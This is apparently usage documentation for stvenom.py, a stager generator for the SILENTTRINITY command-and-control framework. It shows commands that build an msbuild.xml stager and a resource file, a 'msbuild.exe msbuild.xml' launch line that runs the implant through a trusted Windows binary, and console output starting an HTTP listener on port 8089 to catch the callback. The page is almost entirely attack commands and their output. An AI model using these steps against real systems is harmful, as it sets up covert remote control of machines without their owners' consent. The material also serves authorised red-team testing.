# Generating stagers

## Using stvenom.py

Generate a stager for SILENTTRINITY using ***stvenom.py*** is piece of cake.

```
$ python3.7 stvenom.py --help  
usage: stvenom.py [-h] [--ip IP] [--file FILE] stager listener port

positional arguments:
  stager       Stager method
  listener     Listener protocol
  port         Bind Port

optional arguments:
  -h, --help   show this help message and exit
  --ip IP      Bind IP address
  --file FILE  Filename
```

Example:
```
$ python ./stvenom.py msbuild http 8089 --ip $(ip -4 addr show wlp2s0 | grep -oP '(?<=inet\s)\d+(\.\d+){3}')
[+] Generated stager to msbuild.xml
[*] Launch with 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\msbuild.exe msbuild.xml'
[+] Generated resource file: msbuild.res
[*] Launch with 'python3.7 st.py -r msbuild.res'
```

Launch the stager using the resource file generated:
```
$ python3.7 st.py -r msbuild.res


   _____ ______    _______   __________________  _____   ______________  __
  / ___//  _/ /   / ____/ | / /_  __/_  __/ __ \/  _/ | / /  _/_  __/\ \/ /
  \__ \ / // /   / __/ /  |/ / / /   / / / /_/ // //  |/ // /  / /    \  /
 ___/ // // /___/ /___/ /|  / / /   / / / _, _// // /|  // /  / /     / /
/____/___/_____/_____/_/ |_/ /_/   /_/ /_/ |_/___/_/ |_/___/ /_/     /_/

                         Codename: Ánima
                         Version: 0.0.1dev

ST ≫ listeners
ST (listeners) ≫ use http
ST (listeners)(http) ≫ set BindIP 192.168.1.187
ST (listeners)(http) ≫ set Port 8089
ST (listeners)(http) ≫ start                                                                                                       [+] Listener 'http' started successfully!
ST (listeners)(http) ≫ Running on https://192.168.1.187:8089 (CTRL + C to quit)
```